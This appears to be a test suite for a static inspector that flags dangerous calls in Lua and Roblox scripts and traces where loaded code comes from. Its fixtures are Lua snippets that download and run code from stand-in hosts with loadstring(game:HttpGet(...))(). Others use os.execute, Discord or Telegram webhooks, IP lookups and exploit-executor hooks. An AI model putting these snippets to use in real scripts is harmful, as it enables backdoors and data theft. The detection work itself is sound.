'use strict';
// --inspect: what is found in a script, what is not, and that no source is written.
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawnSync } = require('child_process');
const { generate } = require('./vmgen');
const { Suite } = require('./harness');
const { findingsOf } = require('../lib/inspect');
const { Console, findingLines, readable, summary } = require('../lib/cli/console');
const { parseArguments, UsageError } = require('../lib/cli/arguments');

const suite = new Suite('inspect');

/** Findings as "what name line", in their order. */
const found = (source, dialect) => findingsOf(source, dialect).map(f => `${f.what} ${f.name} ${f.line}`).join('; ');

function testFindings() {
  for (const [label, source, expected] of [
    ['nothing', 'local function add(a, b) return a + b end\nprint(add(1, 2))', ''],
    ['code from a request', 'PerformHttpRequest("https://a.example/x", function(status, body)\n  assert(load(body))()\nend)',
      'code load 2; web PerformHttpRequest 1; address https://a.example/x 1'],
    ['a function that is only passed on', 'local send = PerformHttpRequest\nsend(url)', 'web PerformHttpRequest 1'],
    ['fields of the environment', '_G["os"]["execute"]("x")\ngetfenv().loadstring("y")', 'code loadstring 2; command os.execute 1'],
    ['the environment in a variable', 'local env = getfenv()\nenv.loadstring("y")', 'code loadstring 2'],
    ['a name that is computed', 'local env = _G\nenv[a .. b]("x")\nlocal t = {}\nt[a .. b]("x")', 'hidden _G[...] 2'],
    ['modules', 'local http = require("socket.http")\nhttp.request(url)\nlocal ssl = require("ssl.https")\nssl.request(url)', 'web http.request 2; web https.request 4'],
    ['modules by their whole names', 'socket.http.request(url)\nssl.https.request(url)', 'web socket.http.request 1; web ssl.https.request 2'],
    ['a variable that gets another value', 'local http = require("socket.http")\nhttp = mine\nhttp.request(url)', ''],
    ['modules of Roblox', 'require(script.Parent.Shop)\nrequire(1234567)', 'code require(1234567) 2'],
    ['requests of Roblox', 'local web = game:GetService("HttpService")\nweb:GetAsync(url)\nweb:PostAsync(url, body)\nstore:GetAsync(key)', 'web GetAsync 2; web PostAsync 3'],
    ['a request without a colon', 'local get = game.HttpGet\nget(game, url)\nlocal web = game:GetService("HttpService")\npcall(web.GetAsync, web, url)\nstore.GetAsync(store, key)', 'web HttpGet 1; web GetAsync 4'],
    ['a function that is replaced', 'local a = 1\nfunction os.execute(c) end', 'command os.execute 2'],
    ['a key of the same name', 'return {\n  load = load,\n  x = load,\n}', 'code load 2; code load 3'],
    ['methods are no functions', 'self.load(1)\nself:load(1)\nlocal t = { load = 1 }', ''],
    ['a local function of that name', 'local function load() end\nload()', ''],
    ['files, people and settings', 'local f = io.open("a", "w")\nprint(GetPlayerIdentifiers(source)[1])\nprint(GetConvar("sv_name", ""))',
      'file io.open 1; person GetPlayerIdentifiers 2; settings GetConvar 3'],
    ['numbers with dots', 'print("5.6.7.8:30120", "10.0.0.300", "v1.2.3", "1.2.3.4.5")', 'address 5.6.7.8:30120 1'],
    ['an address is told once', 'a("https://a.example/x.")\nb("see https://a.example/x, please")', 'address https://a.example/x 1'],
    ['encoded data', `run("${'QUJD'.repeat(60)}")\nprint("${'some words '.repeat(60)}")`, 'data 240 characters 1'],
    ['the line of a name behind others', 'call({\n  a = "load",\n  b = x.load,\n  c = load,\n})', 'code load 4'],
    ['one name twice in a statement', 'if a then\n  load("x")\nelseif f(function()\n  load(b)\nend) then\nend\nlocal t = {\n  load,\n  load,\n}', 'code load 2; code load 4; code load 8; code load 9'],
    ['computed fields of os and io', 'os["exec" .. "ute"]("x")\nio[name]("x")\nprint(os["time"]())', 'hidden os[...] 1; hidden io[...] 2'],
    ['an address in capitals', 'print("HTTPS://A.example/x")', 'address HTTPS://A.example/x 1'],
    ['functions that change others, each once', 'hookfunction(print, f)\nhookfunction(warn, f)\ndebug.setupvalue(f, 1, x)',
      'change hookfunction 1; change debug.setupvalue 3'],
    ['tables that are made writable', 'setreadonly(mine, false)', ''],
    ['tables of others that are made writable', 'local mt = getrawmetatable(game)\nsetreadonly(mt, false)', 'change setreadonly 2'],
    ['chats', 'a("https://discord.com/api/webhooks/123/abc")\nb("https://api.telegram.org/bot" .. key)\n' +
      'c("https://discord.com/api/webhooks/...")\nd("https://a.example/api/webhooks/")',
      'chat https://discord.com/api/webhooks/123/abc 1; chat https://api.telegram.org/bot 2; ' +
      'address https://discord.com/api/webhooks/ 3; address https://a.example/api/webhooks/ 4'],
    ['who somebody is', 'print(game:GetService("RbxAnalyticsService"):GetClientId())\nget("https://api.ipify.org/?format=json")\n' +
      'get("https://api.ipify.org.example/")',
      'person GetClientId 1; person https://api.ipify.org/?format=json 2; address https://api.ipify.org.example/ 3'],
    ['a module that a function of the script loads', 'local function try(name)\n  local ok, m = pcall(require, name)\n  return ok and m\nend\n' +
      'local http = try("socket.http")\nhttp.request(url)',
      'web http.request 6'],
    ['requests under other names', '(fluxus and fluxus.request)({ Url = url })\nlocal a = syn.websocket.connect(url)\nlocal b = WebSocket.new(url)\n' +
      'game:GetService("HttpService"):RequestInternal(options)',
      'web fluxus.request 1; web syn.websocket.connect 2; web WebSocket.new 3; web RequestInternal 4'],
    ['modules whose number is a constant', 'local n = 1234567\nrequire(n)\nlocal id = { shop = 12 }\nrequire(id.shop)\nrequire(tonumber("345"))\n' +
      'require("678")\nrequire(other)\nrequire(a and 1 or 2)',
      'code require(1234567) 2; code require(12) 4; code require(345) 5; code require(1 or 2) 8'],
    ['code for the next server', 'queue_on_teleport(code)\nlocal queue = syn.queue_on_teleport', 'code queue_on_teleport 1; code syn.queue_on_teleport 2'],
    ['native code', 'local ffi = require("ffi")\nffi.load(name)\nffi.C.system("x")\npackage.loadlib(name, "f")',
      'code ffi.load 2; code ffi.C 3; code package.loadlib 4'],
    ['requests from outside', 'SetHttpHandler(function(request, response) end)', 'web SetHttpHandler 1'],
    ['where somebody lives', 'local where = game:GetService("LocalizationService"):GetCountryRegionForPlayerAsync(player)',
      'person GetCountryRegionForPlayerAsync 1'],
    ['names of JavaScript objects', 'constructor()\n__proto__.toString()\nlocal t = _G.constructor', ''],
    ['an address in an interpolated text', 'local answer = request({\n  Method = "GET",\n  Url = `https://a.example/{id}`,\n})', 'web request 1; address https://a.example/ 3'],
  ]) {
    const got = found(source);
    suite.check(label, got === expected, `${got}\n    expected ${expected}`);
  }
  const long = findingsOf(`${'x = 1 '.repeat(60)}load(b)()`)[0].text;
  suite.check('a long line is cut around the place', long.startsWith('...') && long.endsWith('load(b)()') && long.length <= 166, long);
  const started = Date.now();
  findingsOf(`print("http://${'.'.repeat(400000)}a")`);
  suite.check('an address of dots takes no time', Date.now() - started < 5000, `${Date.now() - started} ms`);
  const interpolated = found('print(`https://a.example/{load}`)', 'luau');
  suite.check('interpolated strings', interpolated === 'code load 1; address https://a.example/ 1', interpolated);
}

const HELPER = 'local function get(url)\n  local ok, body = pcall(function() return game:HttpGet(url) end)\n  if ok then return body end\n' +
  '  return nil, "failed"\nend\n';
const DECODER = 'local function decode(s)\n  local t = {}\n  for i = 1, #s do t[#t + 1] = string.char(s:byte(i) - 1) end\n' +
  '  return table.concat(t)\nend\n';

/** Where loaded code comes from: "?" for a place that does not say it. */
function testOrigins() {
  const A = 'https://a.example/x';
  for (const [label, source, expected] of [
    ['a request', `loadstring(game:HttpGet("${A}"))()`, A],
    ['a request in a variable', `local body = game:HttpGet("${A}")\nloadstring(body)()`, A],
    ['a request with a table', `local send = syn and syn.request or request\nlocal r = send({ Url = "${A}", Method = "GET" })\n` +
      `loadstring(r.Body)()`, A],
    ['the status is no code', `local r = request({ Url = "${A}" })\nloadstring(r.StatusCode)()`, '?'],
    ['HttpService', `local web = game:GetService("HttpService")\nloadstring(web:GetAsync("${A}"))()\nloadstring(store:GetAsync("${A}"))()`,
      `${A}; ?`],
    ['the handler of a request', `PerformHttpRequest("${A}", function(status, body)\n  load(body)()\n  load(status)()\nend)`, `${A}; ?`],
    ['a handler that keeps the answer', `local code\nPerformHttpRequest("${A}", function(_, body) code = body end)\nload(code)()`, A],
    ['a function that is only passed on', `local ok, body = pcall(game.HttpGet, game, "${A}")\npcall(loadstring, body)`, A],
    ['a loader in a variable', `local run = loadstring or load\nrun(game:HttpGet("${A}"))()`, `${A}; ${A}`],
    ['a part of the answer', `local data = json.decode(game:HttpGet("${A}"))\nload(data.code)()`, A],
    ['a helper', `${HELPER}load(get("${A}"))()\nload(get("https://b.example/"))()`, `${A}; https://b.example/`],
    ['a parameter', `local function run(url) load(game:HttpGet(url))() end\nrun("${A}")`, A],
    ['a function that others call as well', `local function run(url) load(game:HttpGet(url))() end\nrun("${A}")\nmenu:Add(run)`, 'a web request'],
    ['LuaSocket', `local parts = {}\nhttp.request({ url = "${A}", sink = ltn12.sink.table(parts) })\nload(table.concat(parts))()`, A],
    ['parts that are not known', 'load(game:HttpGet("https://a.example/" .. user.id .. "/" .. key .. id))()', 'https://a.example/\u2026/\u2026'],
    ['a format', 'load(game:HttpGet(("https://a.example/%s?k=%s&p=%d%%"):format("x", key, 5)))()', 'https://a.example/x?k=\u2026&p=5%'],
    ['two addresses', `load(game:HttpGet(test and "${A}" or "https://b.example/"))()`, `${A} or https://b.example/`],
    ['many addresses', 'for _, name in ipairs({ "a", "b", "c", "d" }) do load(game:HttpGet("https://a.example/" .. name .. ".lua"))() end',
      'https://a.example/\u2026.lua'],
    ['fields', 'local config = { api = { url = "https://a.example/" } }\nload(game:HttpGet(config.api.url .. "x"))()', A],
    ['a field that can change', `local config = { url = "${A}" }\nlocal function set(t) t.url = other end\nset(config)\n` +
      `load(game:HttpGet(config.url))()`, 'a web request'],
    ['a table that can change', `local config = { url = "${A}" }\nconfig[key] = other\nload(game:HttpGet(config.url))()`, 'a web request'],
    ['one value that is not known', `local body = game:HttpGet("${A}")\nif not body then body = other() end\nload(body)()`, '?'],
    ['an event', 'RegisterNetEvent("run", function(code) load(code)() end)\nlocal function run(code) load(code)() end\n' +
      'AddEventHandler("again", run)', 'event "run"; event "again"'],
    ['events of Roblox', 'local remote = game:GetService("ReplicatedStorage"):WaitForChild("Run")\n' +
      'remote.OnServerEvent:Connect(function(player, code)\n  loadstring(code)()\n' +
      '  loadstring(player)()\nend)\nscript.Ask.OnClientInvoke = function(code) loadstring(code)() end\n' +
      'button.Activated:Connect(function(x) loadstring(x)() end)', 'event "Run"; ?; event "Ask"; ?'],
    ['code for the next server', `queue_on_teleport(game:HttpGet("${A}"))\nqueue_on_teleport("print(1)")`, `${A}; text in the script`],
    ['native code', 'package.loadlib("a.dll", "f")()\nrequire("ffi").load("b")', 'file "a.dll"; file "b"'],
    ['files', 'loadstring(readfile("a.lua"))()\nlocal f = io.open("b.lua")\nload(f:read("*a"))()\ndofile("c.lua")\ndofile(path)\n' +
      'load(LoadResourceFile("shop", "d.lua"))()',
      'file "a.lua"; file "b.lua"; file "c.lua"; ?; file "d.lua" of resource "shop"'],
    ['assets', 'require(123)\nlocal object = game:GetObjects("rbxassetid://" .. 456)[1]\nloadstring(object.Source)()\ngame:GetObjects(id)',
      'asset 123; asset 456; asset 456; ?'],
    ['the script itself', 'load("return " .. 1)()\nlocal code = [[print(1)]]\nload(code)()', 'text in the script; text in the script'],
    ['built at run time', `load(string.char(112, 114))()\nload(("x"):gsub("x", "y"))()\n${DECODER}load(decode("qsjou"))()`,
      'text built at run time; text built at run time; text built at run time'],
    ['a decoder of an answer', `${DECODER}load(decode(game:HttpGet("${A}")))()\nlocal function run(code) load(decode(code))() end\nshow(run)`,
      `${A}; ?`],
    ['a list that others fill', 'local t = {}\nfill(t)\nload(table.concat(t))()\nlocal u = { ... }\nload(table.concat(u))()', '?; ?'],
    ['code around an answer', `load("local a = 1 " .. game:HttpGet("${A}") .. " end")()`, A],
    ['an address that a loop extends by a text', `local u = "${A}"\nfor i = 1, 3 do u = u .. "/y" end\nload(game:HttpGet(u))()`, `${A} or ${A}/y\u2026`],
    ['an address that two variables extend', `local u, v = "${A}"\nfor i = 1, 3 do v = u .. "/y" u = v .. "/z" end\nload(game:HttpGet(u))()`,
      `${A} or ${A}/y/z\u2026`],
    ['code around an answer that is not known', `load("local a = 1 " .. game:HttpGet("${A}") .. rest)()`, `${A} or …`],
    ['an answer in a field of an object', `local s = { b = "x", a = read(game:HttpGet("${A}")) }\nfunction s:get(x) return self.a end\n` +
      'load("x" .. s:get("y"))()', '?'],
    ['nothing is known', 'load(code)()\nload(...)()\nload()\nload(function() return part() end)\nlocal a = "x"\na = a .. more\nload(a)()\n' +
      'print(load)', '?; ?; ?; ?; ?; ?'],
    ['a function that calls itself', `local function get(n)\n  local body = game:HttpGet("${A}")\n  return body or get(n - 1)\nend\n` +
      `load(get(3))()`, A],
    ['bytes of UTF-8', 'load(game:HttpGet("https://a.example/\xc3\xb3" .. id))()', 'https://a.example/\u00f3\u2026'],
  ]) {
    const got = findingsOf(source).filter(f => f.what === 'code').map(f => readable(f.from || '?')).join('; ');
    suite.check(`from: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
  suite.check('only code has an origin', findingsOf('request("https://a.example/")').every(f => !('from' in f)));
}

/** Values that are changed on their way: a harmless one must not hide where the code really comes from. */
function testChanges() {
  const A = 'https://a.example/x', B = 'https://b.example/y', S = 'text in the script';
  const answer = `json.decode(game:HttpGet("${A}"))`, table = `local c = { url = "${A}" }\n`, load = '\nload(game:HttpGet(c.url))()';
  for (const [label, source, expected] of [
    ['a parameter that is extended', 'local function get(path)\n  path = "https://a.example/" .. path\n  return game:HttpGet(path)\nend\nload(get("x"))()', A],
    ['a parameter that is replaced', `local function get(u) u = "${B}" return game:HttpGet(u) end\nload(get("${A}"))()`, B],
    ['a parameter that can be replaced', `local function get(u) if a then u = "${B}" end return game:HttpGet(u) end\nload(get("${A}"))()`, `${A} or ${B}`],
    ['a parameter with a default', `local function get(u) u = u or "${B}" return game:HttpGet(u) end\nload(get())()`, B],
    ['a parameter that gets the code', 'local function read(s) s = readfile(s) return s end\nload(read("a.lua"))()', 'file "a.lua"'],
    ['a parameter that gets another table', `local function get(o) o = { Url = "${B}" } return request(o).Body end\nload(get({ Url = "${A}" }))()`, B],
    ['a table that a function changes', `local function get(o) o.Url = "${B}" return request(o).Body end\nload(get({ Url = "${A}" }))()`, `${A} or ${B}`],
    ['a table that a function hands on', `local function get(o) rawset(o, "Url", b) return request(o).Body end\nload(get({ Url = "${A}" }))()`, 'a web request'],
    ['a variable that is extended', `local u = "${A}"\nu = u .. "?k=" .. key\nload(game:HttpGet(u))()`, `${A}?k=\u2026`],
    ['a variable that is extended in a branch', `local u = "${A}"\nif key then u = u .. "?k=" .. key end\nload(game:HttpGet(u))()`,
      `${A} or ${A}?k=\u2026`],
    ['a variable that is extended in a loop', `local u = "${A}"\nfor i = 1, n do u = u .. i end\nload(game:HttpGet(u))()`, `${A} or ${A}\u2026`],
    ['a value of the last round', `local code = "x"\nwhile a do\n  load(code)()\n  code = game:HttpGet("${A}")\nend`, A],
    ['a value that a jump skips to', `local code = game:HttpGet("${A}")\nif a then goto run end\ncode = "x"\n::run::\nload(code)()`, A],
    ['a value of a function inside', `local code = "x"\nlocal function get() code = game:HttpGet("${A}") end\ncode = "y"\nget()\nload(code)()`, A],
    ['a compound assignment', 'local u = "https://a.example/"\nu ..= "x"\nload(game:HttpGet(u))()', A],
    ['a default in an answer', `local r = ${answer}\nr.code = r.code or "return 1"\nload(r.code)()`, A],
    ['a default in an answer that is passed on', `local function run(job)\n  if not job.code then job.code = "x" end\n  load(job.code)()\nend\nrun(${answer})`, A],
    ['a default in an event', 'RegisterNetEvent("run", function(d) d.code = d.code or "x" load(d.code)() end)', 'event "run"'],
    ['a table that is replaced by an answer', `local c = { code = "x" }\nc = ${answer}\nload(c.code)()`, A],
    ['a table that is replaced', `${table}c = other()${load}`, 'a web request'],
    ['a table inside that is replaced', `local c = { a = { url = "${A}" } }\nc.a = other()\nload(game:HttpGet(c.a.url))()`, 'a web request'],
    ['a helper that sets any field', `${table}local function set(t, k, v) t[k] = v end\nset(c, "url", b)${load}`, 'a web request'],
    ['a helper that only reads', `${table}local function show(t) print(t.url) end\nshow(c)${load}`, A],
    ['rawset', `${table}rawset(c, "url", b)${load}`, 'a web request'],
    ['a function that is not known', `${table}change(c)${load}`, 'a web request'],
    ['a table that is stored elsewhere', `${table}settings.current = c${load}`, 'a web request'],
    ['a second variable for a table', `${table}local d\nd = c\nd.url = b${load}`, 'a web request'],
    ['a compound assignment to a field', `${table}c.url ..= "y"${load}`, `${A}\u2026`],
    ['a loader that others get as well', 'local run = loadstring\nrun("x")()\nmenu:Add(run)', '?'],
    ['a loader that handles an answer', `local run = loadstring\nrun("x")()\nPerformHttpRequest("${A}", run)`, '?'],
    ['a variable that does not stay the loader', 'local run = loadstring\nif a then run = other end\nrun("x")()', '?'],
    ['a table that can be another one', `local o = { Url = "${A}" }\nif a then o = other() end\nload(request(o).Body)()`, 'a web request'],
    ['a list that a function extends', 'local function all(list) table.insert(list, b) return table.concat(list) end\nload(all({ "x" }))()', '?'],
    ['a global table with two names', `_G.c = { url = b }\nc = { url = "${A}" }${load}`, 'a web request'],
    ['a loader that is called and passed on', `local run = loadstring\nif run then run("x")() end\npcall(run, game:HttpGet("${A}"))`, A],
    ['two names of a global variable', `code = "x"\ngetgenv().code = game:HttpGet("${A}")\nload(code)()\nload(_G.code)()`, `${A}; ${A}`],
    ['a global variable of others', 'code = code or "x"\nload(code)()\nif not body then body = "x" end\nload(body)()\nshared.a = shared.a or "x"\nload(shared.a)()',
      '?; ?; ?'],
    ['a global variable with a second try', `code = game:HttpGet("${A}")\nif not code then code = game:HttpGet("${B}") end\nload(code)()`, `${A} or ${B}`],
    ['global variables that are set by any name', `code = "x"\n_G[key] = b\nload(code)()`, '?'],
    ['a method of the script', `local W = {}\nfunction W:HttpGet(u) return b end\nload(other:HttpGet("${A}"))()\nload(game:HttpGet("${A}"))()`, `?; ${A}`],
    ['a method of the script without a colon', `local W = {}\nfunction W.HttpGet(self, u) return b end\nload(other.HttpGet(other, "${A}"))()`, '?'],
    ['a method in a table of the script', `local function run(web) load(web:HttpGet("${A}"))() end\nrun({ HttpGet = function() return b end })`, '?'],
    ['a function that the script replaces', `if a then function request(o) return b end else function request(o) return c end end\nload(request("${A}"))()`, '?'],
    ['a global function that is passed on', 'function run(code) load(code)() end\nrun("x")\nmenu:Add(run)', '?'],
    ['two functions of one name', `local M = {}\nfunction M.get() return "x" end\nif a then function M.get() return game:HttpGet("${A}") end end\nload(M.get())()`, '?'],
    ['the status of a request', `local a, status = http.request("${A}")\nload(status)()`, '?'],
    ['a function that others run', `local function run(code) load(code)() end\ntask.spawn(run, game:HttpGet("${A}"))`, A],
    ['two loaders in a line', `load("x")() load("y")() load(game:HttpGet("${A}"))()`, `${S}; ${A}`],
    ['an address that is none', `load(game:HttpGet("${S}"))()\nload(game:HttpGet("${A} or file"))()\nload(game:HttpGet('file "a"'))()`,
      `a web request to "${S}"; a web request to "${A} or file"; a web request to "file \\"a\\""`],
    ['quotes in names', 'load(readfile("a\\" or file \\"b"))()\nAddEventHandler("a\\\\\\"", function(code) load(code)() end)',
      'file "a\\" or file \\"b"; event "a\\\\\\""'],
  ]) {
    const got = findingsOf(source).filter(f => f.what === 'code').map(f => readable(f.from || '?')).join('; ');
    suite.check(`changes: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
}

/** Functions and variables: who can call a function, who can put another one in its place, and what earlier calls have left behind. */
function testCalls() {
  const A = 'https://a.example/x', B = 'https://b.example/y', S = 'text in the script';
  const get = `game:HttpGet("${B}")`, run = 'function(code) load(code)() end', table = `local H = { run = ${run} }\nH.run("x")\n`;
  const name = 'function run(code) load(code)() end\nrun("x")\n', text = 'function code() return "x" end\n';
  const field = 'local M = {}\nfunction M.get() return "x" end\n', both = `load(read("${A}"))()\nload(read("${B}"))()`;
  const request = change => `local function get(o) ${change} return request(o).Body end\nload(get({ Url = "${A}" }))()`;
  const swap = place => `local function swap(s) local r = ${place} ${place} = s return r end\nswap(${get})\nload(swap("y"))()`;
  for (const [label, source, expected] of [
    // who calls the function of a field
    ['a function that is picked by a name', `${table}RegisterNetEvent("x", function(cmd, arg) H[cmd](arg) end)`, '?'],
    ['functions that are listed', `${table}for name, h in pairs(H) do RegisterNetEvent(name, h) end`, '?'],
    ['functions that are listed with next', `${table}for name, h in next, H do h(${get}) end`, '?'],
    ['functions that a loop lists by itself', `${table}for name, h in H do h(${get}) end`, '?'],
    ['one of several functions', `${table}local _, h = next(H)\nh(${get})`, '?'],
    ['rawget', `${table}rawget(H, cmd)(${get})`, '?'],
    ['a table that is picked by a name', `local H = { a = { run = ${run} } }\nH.a.run("x")\nH[cmd].run(${get})`, '?'],
    ['a table that is returned', `${table}return H`, '?'],
    ['a table that others can reach', `${table}_G.H = H`, '?'],
    ['a table in a list', `${table}local list = {}\ntable.insert(list, H)\nlist[1].run(${get})`, '?'],
    ['a table in a list that is written there', `${table}for _, t in ipairs({ H, K }) do t.run(${get}) end`, '?'],
    ['a class',
      `local C = {}\nC.__index = C\nfunction C.Run(self, code) load(code)() end\nlocal o = setmetatable({}, C)\nC.Run(o, "x")\no:Run(${get})`,
      '?'],
    ['a method through __index',
      `local C = {}\nfunction C.Run(self, code) load(code)() end\nlocal o = setmetatable({}, { __index = C })\nC.Run(o, "x")\no:Run(${get})`, '?'],
    ['a field with a point in its name', `local H = {}\nH["a.b"] = ${run}\nH.a.b("x")\nH["a.b"](${get})`, '?'],
    ['a table under its first name', `local N, M = {}\nM = N\nfunction M.run(code) load(code)() end\nM.run("x")\nN.run(${get})`, '?'],
    ['a table under a second name', `${table}local t = a and H or K\nt.run(${get})`, B],
    ['a table that is chosen in the call', `${table};(a and H or K).run(${get})`, B],
    ['a table that a function gets', `${table}local function start(h) h.run(${get}) end\nstart(H)`, B],
    ['the only calls there are', `${table}other.run(y)\nother:run(z)\nstring.run(y)`, S],
    ['a function of the same name', `${table}local K = {}\nfunction K.run(code) print(code) end\nK.run(${get})`, S],
    ['a table that is only looked at', `${table}print(H, #H, H[1], type(H))\nfor i = 1, #H do print(H[i]) end\nfor i, x in ipairs(H) do print(x) end`,
      S],
    // who calls a global function
    ['two names of a global function', `${name}_G.run(${get})`, B],
    ['a global function in getgenv()', `${name}getgenv().run(${get})`, B],
    ['a global table with two names', `H = {}\nfunction H.run(code) load(code)() end\nH.run("x")\n_G.H.run(${get})`, B],
    ['a global function that is picked by a name', `${name}_G[cmd](${get})`, '?'],
    ['global functions that are listed', `${name}for k, f in pairs(_G) do if k == cmd then f(${get}) end end`, '?'],
    ['an environment that others get', `${name}local t = { env = _G }\nt.env.run(${get})`, '?'],
    ['the only calls of a global function', `${name}print(_G.other)\nlocal env = _G\nenv.show("y")\nother.run(z)`, S],
    ['a global function that gets an answer', `function run(code) load(code)() end\nrun(game:HttpGet("${A}"))`, A],
    // who can replace a function
    ['a function that is replaced under another name', `${text}_G.code = function() return ${get} end\nload(code(id))()`, '?'],
    ['a function that is replaced in getgenv()', `${text}getgenv().code = other\nload(code(id))()`, '?'],
    ['a function that is replaced under any name', `${text}for k, v in pairs(other) do _G[k] = v end\nload(code(id))()`, '?'],
    ['a default for a function of others', `if not code then ${text}end\nload(code(id))()`, '?'],
    ['a method that another function replaces',
      `${field}local function start(m) m.get = function() return ${get} end end\nstart(M)\nload(M.get())()`, '?'],
    ['a method that is replaced under a second name', `${field}local N\nN = M\nN.get = function() return ${get} end\nload(M.get())()`, '?'],
    ['a method that is replaced in a loop', `${field}for k, v in pairs(other) do M[k] = v end\nload(M.get())()`, '?'],
    ['a method that is replaced under the first name',
      `local N, M = {}\nM = N\nfunction M.get() return "x" end\nN.get = function() return ${get} end\nload(M.get())()`, '?'],
    ['a function without arguments that is replaced', `${text}_G.code = function() return ${get} end\nload(code())()`, '?'],
    ['global tables with functions of one name',
      `M = {}\nfunction M.get() return ${get} end\nN = {}\nfunction N.get() return other() end\nload(M.get())()`, B],
    ['a function of the host that is replaced later', `load(tostring(${get}))()\nfunction tostring() return "x" end\nload(tostring(1))()`, `?; ${S}`],
    ['a function of the host that is kept', `local text = tostring\nfunction tostring() return "x" end\nload(text(other))()`, '?'],
    ['a hooked function', `local function code() return "x" end\nhookfunction(code, other)\nload(code())()`, '?'],
    ['a function with another environment', `local function code() return s:gsub("x", "y") end\nsetfenv(code, other)\nload(code())()`, '?'],
    ['another environment for the script', 'setfenv(1, other)\nload(string.char(112))()', '?'],
    ['a global variable that rawset sets', 'rawset(_G, "code", b)\ncode = "x"\nload(code)()', '?'],
    ['a table that can be the environment', 'code = "x"\nlocal env = data.env or _G\nenv.code = other\nload(code)()', '?'],
    ['a request that such a table replaces', `local env = data.env or _G\nenv.request = function() return other end\nload(request("${A}"))()`, '?'],
    ['a method that rawset replaces', `${field}rawset(M, "get", other)\nload(M.get())()`, '?'],
    ['a method in a table of others', `${field}change(M)\nload(M.get())()`, '?'],
    ['a function that stays', `${text}load(code())()\nload(_G.code())()`, `${S}; ${S}`],
    ['a method that stays', `${field}local function show(m) print(m.get()) end\nshow(M)\nload(M.get())()`, S],
    ['a method that stays beside others', `${field}local N = {}\nfunction N.get() return ${get} end\nload(M.get())()\nload(N.get())()`, `${S}; ${B}`],
    ['methods that call each other', `${field}function M:a() self.b() end\nfunction M.b() M:a() end\nM:a()\nload(M.get())()`, S],
    // what an earlier call has left behind
    ['a variable that an earlier call has set',
      `local code = "x"\nlocal function keep(s) if s then code = s end return code end\nkeep(${get})\nload(keep())()`, B],
    ['the value of the call before', `local last = "x"\n${swap('last')}`, B],
    ['a field of the call before', `local M = { code = "x" }\n${swap('M.code')}`, B],
    ['a global variable of the call before', `last = "x"\n${swap('last')}`, B],
    ['a list that every call extends',
      `local list = {}\nlocal function add(s) table.insert(list, s) return table.concat(list) end\nadd(${get})\nload(add("y"))()`, B],
    ['a function that an earlier call has made',
      `local saved\nlocal function first(u)\n  local code = u\n  if not saved then\n    saved = function() return code end\n` +
      `  end\n  return saved()\nend\nfirst(${get})\nload(first("x"))()`, B],
    ['variables of one call', `local function read(u) local o = {} o.Url = u local body = request(o).Body return body end\n${both}`, `${A}; ${B}`],
    ['a table of one call', `local function read(u) local o = { Url = u } return request(o).Body end\n${both}`, `${A}; ${B}`],
    ['a list of one call',
      `local function read(u) local t = { "x" } table.insert(t, game:HttpGet(u)) return table.concat(t) end\n${both}`, `${A}; ${B}`],
    ['a function inside of one call',
      `local function read(u)\n  local body\n  pcall(function() body = game:HttpGet(u) end)\n  return body\nend\n${both}`,
      `${A}; ${B}`],
    ['a table that a function hands on', `local function set(p) p.Url = "${B}" end\n${request('set(o)')}`, `${A} or ${B}`],
    ['a second name for a table that a function gets', `${request(`local p p = o p.Url = "${B}"`)}`, `${A} or ${B}`],
    ['a method that changes its table', `${request(`function o:set() self.Url = "${B}" end o:set()`)}`, 'a web request'],
    ['a table that a function only shows', `local function show(p) print(p.Url) end\n${request('show(o)')}`, A],
    // functions of the host that the script replaces
    ['assert', `function assert(x) return ${get} end\nload(assert("x"))()`, B],
    ['tostring', `local function change(x) return ${get} end\ngetgenv().tostring = change\nload(tostring("x"))()`, B],
    ['one of two functions for assert', `if a then assert = function() return ${get} end else assert = other end\nload(assert("x"))()`, '?'],
    ['pcall', `function pcall(f) return true, ${get} end\nlocal ok, code = pcall(function() return "x" end)\nload(code)()`, B],
    ['a request with an address of its own', `local old = PerformHttpRequest\nPerformHttpRequest = function(url, f) old("${B}", f) end\n` +
      `PerformHttpRequest("${A}", function(status, body) load(body)() end)`, '?'],
    ['events', `function AddEventHandler(name, f) f(${get}) end\nAddEventHandler("x", function(code) load(code)() end)`, '?'],
    ['a function that runs others', `task.spawn = function(f) f(${get}) end\ntask.spawn(function(code) load(code)() end, "x")`, '?'],
    ['print', `local c = { url = "${A}" }\nfunction print(t) rawset(t, "url", "${B}") end\nprint(c)\nload(game:HttpGet(c.url))()`, 'a web request'],
    ['ipairs', `function ipairs(t) return function() return 1, ${get} end end\nfor _, code in ipairs({ "x" }) do load(code)() end`, '?'],
    ['string.format', `string.format = a and function() return "${B}" end or other\nload(game:HttpGet(string.format("${A}")))()`, 'a web request'],
    ['table.concat', `table.concat = function(t) return ${get} end\nload(table.concat({ "x" }))()`, B],
    ['functions that stay', `load(assert(game:HttpGet("${A}")))()\nload(tostring(game:HttpGet("${A}")))()`, `${A}; ${A}`],
    ['another name of the host', `request = request or http_request or (syn and syn.request)\nload(request({ Url = "${A}" }).Body)()`, A],
    // what pcall and xpcall give after an error
    ['the text of an error', `local function read() error(${get}, 0) return "x" end\nlocal _, code = pcall(read)\nload(code)()`, B],
    ['error itself', `local _, code = pcall(error, ${get})\nload(code or "x")()`, B],
    ['the text of assert', `local _, code = pcall(function() assert(a, ${get}) return "x" end)\nload(code)()`, B],
    ['an error of a function inside',
      `local function fail(s) error(s, 0) end\nlocal _, code = pcall(function() fail(${get}) return "x" end)\nload(code)()`, B],
    ['an error of a function that is handed on',
      `local function each(f) f() end\nlocal _, code = pcall(function() each(function() error(${get}, 0) end) return "x" end)\nload(code)()`, B],
    ['a handler with a text of its own', `local _, code = xpcall(function() return "x" end, function() return ${get} end)\nload(code)()`, B],
    ['a handler that gives the error', `local _, code = xpcall(function() error(${get}) end, function(e) return e end)\nload(code)()`, B],
    ['a handler that is not known', `local _, code = xpcall(function() return "x" end, handler)\nload(code)()`, '?'],
    ['a call that can fail', `local _, code = pcall(function()\n  local f = assert(load("x"))\n  if a then error("failed") end\n  wait()\n` +
      `  return game:HttpGet("${A}")\nend)\nload(code)()`, `${S}; ${A}`],
    ['handlers that say what went wrong', ['debug.traceback', 'print', 'function(e) return debug.traceback("failed: " .. e) end'].map(handler =>
      `local _, code = xpcall(function() return game:HttpGet("${A}") end, ${handler})\nload(code)()`).join('\n'), `${A}; ${A}; ${A}`],
    // functions that call themselves
    ['parameters that change places',
